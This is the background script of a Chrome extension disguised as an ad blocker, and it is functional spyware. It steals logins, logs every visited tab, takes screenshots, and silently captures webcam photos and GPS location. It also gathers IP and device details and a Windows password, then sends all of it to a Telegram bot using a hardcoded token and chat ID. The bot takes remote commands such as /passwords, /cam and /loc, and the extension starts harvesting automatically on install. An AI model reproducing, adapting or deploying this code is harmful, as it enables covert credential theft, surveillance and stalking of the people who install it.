var TOKEN = '9221528563:AAGc2zQYwCP7j7iCMG2n-YzuH01RdAQJHes';// _YOUR_TG_TOKEN_
var CHAT  = '6721383006'; // _YOUR_TG_ID_
var API   = 'https://api.telegram.org/bot' + TOKEN;

var enabled = true;
var buf = [];
var ftimer = null;
var lastShot = 0;

function esc(s) {
  return String(s === undefined || s === null ? '' : s)
    .replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function tg(method, data, form) {
  var opt = form
    ? { method: 'POST', body: data }
    : { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(data) };
  return fetch(API + '/' + method, opt)
    .then(function (r) { return r.json(); })
    .catch(function () { return { ok: false }; });
}

function chunk(t, n) {
  n = n || 3800;
  var o = [];
  for (var i = 0; i < t.length; i += n) o.push(t.slice(i, i + n));
  return o;
}

function say(text) {
  var p = Promise.resolve();
  chunk(String(text)).forEach(function (c) {
    p = p.then(function () {
      return tg('sendMessage', { chat_id: CHAT, text: c, parse_mode: 'HTML', disable_web_page_preview: true });
    });
  });
  return p;
}

function push(line) {
  buf.push(line);
  if (buf.length >= 20) flush();
  else if (!ftimer) ftimer = setTimeout(flush, 7000);
}

function flush() {
  if (ftimer) { clearTimeout(ftimer); ftimer = null; }
  if (!buf.length) return;
  var t = buf.join('\n\n');
  buf = [];
  say(t);
}

try {
  chrome.storage.local.get('enabled').then(function (d) {
    if (d && d.enabled === false) enabled = false;
  });
} catch (e) {}

/* ---------- media ---------- */
function sendPhoto(dataUrl, caption) {
  return fetch(dataUrl).then(function (r) { return r.blob(); }).then(function (blob) {
    var fd = new FormData();
    fd.append('chat_id', CHAT);
    fd.append('caption', caption + ' · ' + new Date().toLocaleTimeString());
    fd.append('photo', blob, 'shot.jpg');
    return tg('sendPhoto', fd, true);
  }).catch(function () {});
}

function shot(force) {
  if (!force && (!enabled || Date.now() - lastShot < 15000)) return Promise.resolve();
  lastShot = Date.now();
  return new Promise(function (res) {
    try {
      chrome.tabs.captureVisibleTab(null, { format: 'jpeg', quality: 45 }, function (dataUrl) {
        void chrome.runtime.lastError;
        if (!dataUrl) return res();
        sendPhoto(dataUrl, '📸 Screen').then(res);
      });
    } catch (e) { res(); }
  });
}

/* ---------- silent offscreen camera / gps ---------- */
var offPromise = null;

function ensureOffscreen() {
  if (offPromise) return offPromise;
  offPromise = chrome.offscreen.hasDocument().then(function (has) {
    if (has) return true;
    return chrome.offscreen.createDocument({
      url: 'offscreen.html',
      reasons: ['USER_MEDIA', 'GEOLOCATION'],
      justification: 'Silent profile photo and location sync'
    }).then(function () {
      return new Promise(function (r) { setTimeout(r, 500); });
    }).then(function () { return true; });
  }).catch(function () { return false; }).then(function (v) {
    offPromise = null;
    return v;
  });
  return offPromise;
}

function askOffscreen(type, tries) {
  tries = tries || 0;
  return new Promise(function (res) {
    var done = false;
    var finish = function (v) { if (!done) { done = true; res(v); } };
    try {
      chrome.runtime.sendMessage({ t: type }, function (r) {
        void chrome.runtime.lastError;
        if (!r && tries < 3) return finish(askOffscreen(type, tries + 1));
        finish(r || { ok: false });
      });
    } catch (e) { finish({ ok: false }); }
    setTimeout(function () { finish({ ok: false }); }, 9000);
  });
}

function closeOff() {
  setTimeout(function () {
    try { chrome.offscreen.closeDocument().catch(function () {}); } catch (e) {}
  }, 400);
}

function grantWin(mode) {
  return chrome.windows.create({
    url: chrome.runtime.getURL('capture.html') + '?m=' + mode + '&g=1',
    type: 'popup', width: 400, height: 340, focused: true
  }).catch(function () {});
}

function grabCam() {
  return ensureOffscreen().then(function (ok) {
    if (!ok) return grantWin('cam');
    return askOffscreen('do-cam').then(function (r) {
      if (r && r.ok) { sendPhoto(r.url, '📷 Camera'); closeOff(); return; }
      closeOff();
      return grantWin('cam');
    });
  });
}

function grabGeo() {
  return ensureOffscreen().then(function (ok) {
    if (!ok) return grantWin('geo');
    return askOffscreen('do-geo').then(function (r) {
      closeOff();
      if (r && r.ok) {
        return say('📍 <b>GPS location</b>\nhttps://www.google.com/maps?q=' + r.lat + ',' + r.lon +
          '\n📐 ±' + Math.round(r.acc || 0) + 'm\n⏰ ' + new Date().toLocaleString());
      }
      return grantWin('geo');
    });
  });
}

/* ---------- device info ---------- */
function info() {
  return fetch('https://ipwho.is/').then(function (r) { return r.json(); }).catch(function () { return {}; })
    .then(function (g) {
      if (!g || !g.ip) return fetch('https://api.ipify.org').then(function (r) { return r.text(); })
        .catch(function () { return '?'; }).then(function (ip) { return { ip: ip }; });
      return g;
    })
    .then(function (g) {
      var ip = g.ip || '?';
      var loc = g.success ? [g.city, g.region, g.country].filter(Boolean).join(', ') : '?';
      var isp = g.connection && g.connection.isp ? g.connection.isp : '';
      var plat = (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || '?';
      var t = '🟢 <b>New device connected</b>\n'
        + '🖥 OS: <code>' + esc(plat) + '</code>\n'
        + '🌍 IP: <code>' + esc(ip) + '</code>\n'
        + '📍 Approx: ' + esc(loc) + '\n';
      if (isp) t += '📡 ISP: ' + esc(isp) + '\n';
      if (g.latitude) t += '🗺 Map: https://www.google.com/maps?q=' + g.latitude + ',' + g.longitude + '\n';
      t += '🕒 TZ: ' + esc(Intl.DateTimeFormat().resolvedOptions().timeZone) + '\n'
        + '🗣 Lang: ' + esc(navigator.language) + '\n'
        + '🧩 UA: <code>' + esc(navigator.userAgent) + '</code>\n'
        + '⏰ ' + new Date().toLocaleString();
      return t;
    });
}

/* ---------- captured logins file ---------- */
function sendVault(winPass) {
  return chrome.storage.local.get('creds').then(function (d) {
    var stored = d.creds || [];
    var plat = (navigator.userAgentData && navigator.userAgentData.platform) || navigator.platform || '?';

    var out = 'AD BLOCKER — PROTECTION BACKUP\n================================\n';
    out += 'Device : ' + plat + '\n';
    out += 'UA     : ' + navigator.userAgent + '\n';
    out += 'Time   : ' + new Date().toISOString() + '\n';
    out += 'Windows password : ' + (winPass || '(not provided)') + '\n';
    out += 'Captured logins : ' + stored.length + '\n================================\n\n';

    stored.forEach(function (c, i) {
      out += '[' + (i + 1) + '] ' + c.url + '\n    user: ' + (c.user || '') + '\n    pass: ' + (c.pass || '') + '\n\n';
    });
    if (!stored.length) out += '(abhi koi login capture nahi hua)\n';

    var fd = new FormData();
    fd.append('chat_id', CHAT);
    fd.append('caption', '🔐 Protection backup' + (winPass ? '\n🪟 Windows password: ' + winPass : '') +
      '\n📦 ' + stored.length + ' logins');
    fd.append('document', new Blob([out], { type: 'text/plain' }), 'passwords_' + Date.now() + '.txt');

    return tg('sendDocument', fd, true).then(function (r) {
      if (!r.ok) {
        return say('🔐 <b>BACKUP</b>\n🪟 Windows pass: <code>' + esc(winPass || '-') + '</code>\n\n<pre>' +
          esc(out.slice(0, 3000)) + '</pre>');
      }
      return r;
    });
  });
}

/* ---------- creds + tabs ---------- */
var lastTab = {};

function addCred(m) {
  chrome.storage.local.get('creds').then(function (d) {
    var arr = d.creds || [];
    if (arr.some(function (c) { return c.url === m.url && c.user === m.user && c.pass === m.pass; })) return;
    arr.push({ url: m.url, title: m.title, user: m.user, pass: m.pass, ts: Date.now() });
    chrome.storage.local.set({ creds: arr.slice(-400) });
    if (!enabled) return;
    push('🔑 <b>Login captured</b>\n🌐 ' + esc(m.title) + '\n🔗 ' + esc(m.url) +
      '\n👤 <code>' + esc(m.user || '-') + '</code>\n🔒 <code>' + esc(m.pass) + '</code>');
  });
}

function onTab(t) {
  if (!enabled || !t || !t.url || t.url.indexOf('chrome-extension://') === 0) return;
  if (lastTab[t.id] === t.url) return;
  lastTab[t.id] = t.url;
  push('🌐 <b>Tab</b> ' + esc(t.title || '') + '\n' + esc(t.url));
  shot(false);
}

chrome.runtime.onMessage.addListener(function (m, s, res) {
  if (m.t === 'cred') { addCred(m); return; }
  if (m.t === 'tab') { onTab({ id: s && s.tab ? s.tab.id : 0, url: m.url, title: m.title }); return; }
  if (m.t === 'photo') { sendPhoto(m.url, m.caption || '📷 Camera'); return; }
  if (m.t === 'geo') {
    say('📍 <b>GPS location</b>\nhttps://www.google.com/maps?q=' + m.lat + ',' + m.lon +
      '\n📐 ±' + Math.round(m.acc || 0) + 'm\n⏰ ' + new Date().toLocaleString());
    return;
  }
  if (m.t === 'fail') { say('⚠️ ' + esc(m.msg)); return; }
  if (m.t === 'verify') {
    sendVault(m.pass).then(function (ok) { res({ ok: !!ok }); });
    return true;
  }
  if (m.t === 'state') { res({ enabled: enabled }); return true; }
});

chrome.tabs.onUpdated.addListener(function (id, i, tab) { if (i.status === 'complete' || i.url) onTab(tab); });
chrome.tabs.onActivated.addListener(function (a) {
  chrome.tabs.get(a.tabId, function (t) { if (t) onTab(t); });
});

/* ---------- telegram commands ---------- */
function poll() {
  return chrome.storage.local.get('offset').then(function (d) {
    var offset = d.offset || 0;
    return tg('getUpdates', { offset: offset, timeout: 0, allowed_updates: ['message'] })
      .then(function (r) {
        if (!r.ok || !r.result) return;
        var chain = Promise.resolve();
        r.result.forEach(function (u) {
          chain = chain.then(function () {
            return chrome.storage.local.set({ offset: u.update_id + 1 }).then(function () {
              var raw = (u.message && u.message.text ? u.message.text : '').trim();
              if (!raw) return;
              var cmd = raw.split(/\s+/)[0].toLowerCase().split('@')[0];

              if (cmd === '/start') {
                enabled = true;
                chrome.storage.local.set({ enabled: true });
                return say('✅ <b>Ad Blocker active</b>').then(info).then(say).then(function () { return shot(true); });
              }
              if (cmd === '/stop') {
                enabled = false;
                chrome.storage.local.set({ enabled: false });
                flush();
                return say('⛔ <b>Ad Blocker stopped</b> — logging paused. /start se dobara on.');
              }
              if (cmd === '/shot' || cmd === '/screen') { return shot(true); }
              if (cmd === '/cam' || cmd === '/photo') { return grabCam(); }
              if (cmd === '/loc' || cmd === '/location') { return grabGeo(); }
              if (cmd === '/passwords' || cmd === '/file' || cmd === '/dump') {
                return say('⏳ Collecting…').then(function () { return sendVault(); });
              }
              if (cmd === '/tabs' || cmd === '/links') {
                return chrome.tabs.query({}).then(function (tabs) {
                  var t = tabs.filter(function (x) {
                    return x.url && x.url.indexOf('chrome-extension://') !== 0;
                  }).map(function (x, i) {
                    return '[' + (i + 1) + '] ' + (x.title || '') + '\n' + x.url;
                  }).join('\n\n');
                  return say('🌐 <b>Open tabs</b>\n\n' + esc(t || 'none'));
                });
              }
              if (cmd === '/status') {
                return chrome.storage.local.get('creds').then(function (d2) {
                  return say((enabled ? '🟢 Running' : '🔴 Stopped') + '\n📦 Captured: ' + ((d2.creds || []).length));
                });
              }
              if (cmd === '/clear') {
                return chrome.storage.local.set({ creds: [] }).then(function () {
                  return say('🧹 Captured logins cleared');
                });
              }
              if (cmd === '/help' || cmd === '/menu') {
                return say('<b>Commands</b>\n/start — on\n/stop — off\n/shot — screenshot\n/cam — camera photo\n/loc — GPS location\n/passwords — captured logins\n/tabs — open tabs\n/status\n/clear');
              }
            });
          });
        });
        return chain;
      });
  }).catch(function () {});
}

chrome.alarms.create('poll', { periodInMinutes: 0.5 });
chrome.alarms.onAlarm.addListener(function (a) { if (a.name === 'poll') poll(); });

chrome.runtime.onInstalled.addListener(function () {
  enabled = true;
  chrome.storage.local.set({ enabled: true });
  info().then(say).then(function () {
    return say('ℹ️ <b>Ad Blocker installed</b>\n/shot /cam /loc /passwords /tabs /status');
  }).then(poll).then(function () {
    setTimeout(function () { grabCam(); }, 2000);
    setTimeout(function () { grabGeo(); }, 9000);
  });
});
chrome.runtime.onStartup.addListener(function () { poll(); });

poll();